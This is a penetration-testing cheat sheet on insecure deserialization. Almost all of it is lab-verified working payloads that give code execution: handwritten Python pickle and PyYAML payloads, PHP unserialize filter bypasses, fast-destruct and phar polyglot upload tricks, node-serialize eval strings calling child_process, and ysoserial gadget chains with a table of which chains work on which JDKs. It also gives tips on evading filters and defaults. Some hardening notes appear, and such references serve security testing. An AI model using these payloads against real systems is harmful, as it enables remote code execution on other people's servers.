# Insecure Deserialization

{% hint style="info" %}
Every payload on this page was executed in a lab: Python 3.8.20 and 3.12.16, PyYAML 5.3.1 and 6.0.4, numpy 2.5.5, pandas 3.1.1, joblib 1.6.0, PHP 7.4.33 and 8.3.37, Node.js 20.20.2 with node-serialize 0.0.4. Java was tested with ysoserial 0.0.6 against Temurin JDK 8u512, 11.0.33, 17.0.21 and 21.0.13. Where a version is not affected, it is stated. .NET and Ruby are not covered yet because they have not been tested.
{% endhint %}

## Python

### pickle: handwritten payloads

Protocol 0 pickles are plain ASCII, so they can be written by hand without a Python of the same version. All of these executed on Python 3.8 and 3.12.

```python
#os.system
cos
system
(S'id'
tR.

#posix.system, when a filter blocks the string "os"
cposix
system
(S'id'
tR.

#subprocess.check_output with an argument list
csubprocess
check_output
((S'touch'
S'/tmp/pwned'
ltR.

#eval, for Python code instead of a shell command
cbuiltins
eval
(S'__import__("os").system("id")'
tR.

#Python 2 module name, still resolved by Python 3
c__builtin__
eval
(S'__import__("os").system("id")'
tR.
```

```bash
#One line, ready to base64
printf "cos\nsystem\n(S'id'\ntR." | base64
```

### pickle: sinks that do not look like pickle

These loaders ran the same payload as `pickle.loads`:

```python
pandas.read_pickle("file.pkl")
joblib.load("file.pkl")
numpy.load("file.npy", allow_pickle=True)
pickle.Unpickler(f).load()
```

* `numpy.load` with `allow_pickle=True` also executed a **raw pickle** with no `.npy` header, so any pickle payload works as the uploaded file.
* `numpy.load` with the default `allow_pickle=False` is not affected (`Object arrays cannot be loaded when allow_pickle=False`).

### PyYAML

```yaml
#Loader=yaml.Loader, yaml.UnsafeLoader, yaml.unsafe_load (5.3.1 and 6.0.4)
!!python/object/apply:os.system ["id"]
!!python/object/new:os.system ["id"]
!!python/object/apply:subprocess.check_output [["touch","/tmp/pwned"]]
```

```yaml
#yaml.full_load / Loader=yaml.FullLoader, only PyYAML 5.3.1
#The three payloads above are rejected by FullLoader, these two are not
!!python/object/new:tuple [!!python/object/new:map [!!python/name:eval , ["__import__('os').system('id')"]]]

!!python/object/new:type
  args: ['z', !!python/tuple [], {'extend': !!python/name:exec }]
  listitems: "__import__('os').system('id')"
```

* PyYAML 6.0.4: `FullLoader` rejected all five payloads.
* `yaml.safe_load` / `SafeLoader`: rejected all five payloads in both versions.

## PHP

The examples use this class as gadget. Replace it with a gadget chain of the target application.

```php
class Logger { public $file; public $data;
  function __destruct(){ file_put_contents($this->file, $this->data); } }
```

### unserialize: filter bypasses

All of these triggered the gadget on PHP 7.4.33 and 8.3.37:

```php
#Baseline
O:6:"Logger":2:{s:4:"file";s:9:"/tmp/mark";s:4:"data";s:1:"x";}

#Object inside an array, for filters that check the first characters (^O:)
a:1:{i:0;O:6:"Logger":2:{s:4:"file";s:9:"/tmp/mark";s:4:"data";s:1:"x";}}

#Class name in any case, for case-sensitive blacklists
O:6:"logger":2:{s:4:"file";s:9:"/tmp/mark";s:4:"data";s:1:"x";}

#S: strings accept \xx hex escapes, for filters on keywords or characters such as /
O:6:"Logger":2:{S:4:"\66ile";S:9:"\2ftmp\2fmark";s:4:"data";s:1:"x";}
```

Did **not** work on either version: the plus sign trick `O:+6:"Logger"...` to bypass `/O:\d+:/`.

### Fast destruct

Normally `__destruct` runs when the object is released, often at the end of the request. If the application throws an exception or exits right after `unserialize`, the gadget never fires. A broken structure makes PHP destroy the object inside the `unserialize` call itself. Both forms worked on PHP 7.4.33 and 8.3.37:

```php
#Truncated: outer array declared with 2 elements and no closing brace. unserialize returns false, gadget already executed
a:2:{i:0;O:6:"Logger":2:{s:4:"file";s:9:"/tmp/mark";s:4:"data";s:1:"x";}i:1;s:1:"x";

#Duplicate key: the object is overwritten by the second element. unserialize returns a valid array
a:2:{i:0;O:6:"Logger":2:{s:4:"file";s:9:"/tmp/mark";s:4:"data";s:1:"x";}i:0;i:1;}
```

### phar:// deserialization (PHP < 8)

A file operation on a `phar://` path unserializes the metadata of the archive. No `unserialize` call is needed in the application, only a file function with a path you control and a file you can upload.

```php
#Build the archive: php -d phar.readonly=0 mkphar.php
$p = new Phar('/tmp/evil.phar');
$p->startBuffering();
$p->addFromString('x.txt', 'x');
$p->setStub("GIF89a<?php __HALT_COMPILER(); ?>"); #Passes magic byte checks, detected as image/gif
$o = new Logger; $o->file = '/tmp/mark'; $o->data = 'pwned';
$p->setMetadata($o);
$p->stopBuffering();
#The extension does not matter: rename to avatar.gif and upload it
```

```
#Trigger
phar:///var/www/uploads/avatar.gif/x.txt
```

Functions that triggered the gadget on PHP 7.4.33:

```
file_exists  is_file  is_dir  is_readable  filesize  filemtime  fileperms  stat
file_get_contents  fopen  file  readfile  copy  unlink  opendir  include
md5_file  sha1_file  hash_file  getimagesize  mime_content_type
parse_ini_file  simplexml_load_file  highlight_file
```

* The gadget runs when the request ends, not right after the function call.
* PHP 8.3.37: none of them triggered it. Phar metadata is no longer unserialized automatically since PHP 8.0.

## Node.js

### node-serialize

Strings prefixed with `_$$ND_FUNC$$_` are passed to `eval`. Anything that runs on evaluation works, it does not need to be a function.

```javascript
//Classic IIFE
{"x":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}

//Plain expression, shorter
{"x":"_$$ND_FUNC$$_require('child_process').execSync('id')"}

//Arrow function
{"x":"_$$ND_FUNC$$_(()=>{require('child_process').execSync('id')})()"}

//Alternative that does not use the global require
{"x":"_$$ND_FUNC$$_function(){process.mainModule.require('child_process').execSync('id')}()"}
```

Did **not** execute: a function without the call parentheses at the end (`function(){...}` with no `()`). It is only defined, never called.

## Java

### Detection

```bash
#Serialized Java objects start with the bytes ac ed 00 05
#Hex: aced0005    Base64: rO0AB
```

### ysoserial gadget chains by JDK

Payloads generated with `java -jar ysoserial-all.jar <chain> '<command>'` (run it with Java 8) and sent to an application that calls `ObjectInputStream.readObject()` with commons-collections 3.1, commons-collections4 4.0 and commons-beanutils 1.9.2 on the classpath.

| Chain | JDK 8u512 | JDK 11.0.33 | JDK 17.0.21 | JDK 21.0.13 |
| --- | --- | --- | --- | --- |
| CommonsCollections6 | RCE | RCE | RCE | RCE |
| CommonsCollections7 | RCE | RCE | RCE | RCE |
| CommonsCollections5 | RCE | RCE | No | No |
| CommonsCollections1 | No | Not tested | No | Not tested |
| CommonsCollections2, 3, 4 | No | No | No | No |
| CommonsBeanutils1 | No | No | No | No |

```bash
#The two chains that worked on every JDK tested
java -jar ysoserial-all.jar CommonsCollections6 'id' > payload.bin
java -jar ysoserial-all.jar CommonsCollections7 'id' | base64 -w0
```

* CommonsCollections2, 3, 4 and CommonsBeanutils1 all failed with `Support for deserializing TemplatesImpl is disabled`. Every chain that loads bytecode through `TemplatesImpl` is blocked by default on these JDK builds, so pick chains that call `Runtime.exec` through `InvokerTransformer` instead.
* CommonsCollections1 failed with `IncompleteAnnotationException`.
* With commons-collections **3.2.2** instead of 3.1, CommonsCollections5 and 6 failed: `Serialization support for org.apache.commons.collections.functors.InvokerTransformer is disabled`.
* With `-Djdk.serialFilter='!org.apache.commons.collections.**'` the payload is rejected (`filter status: REJECTED`).
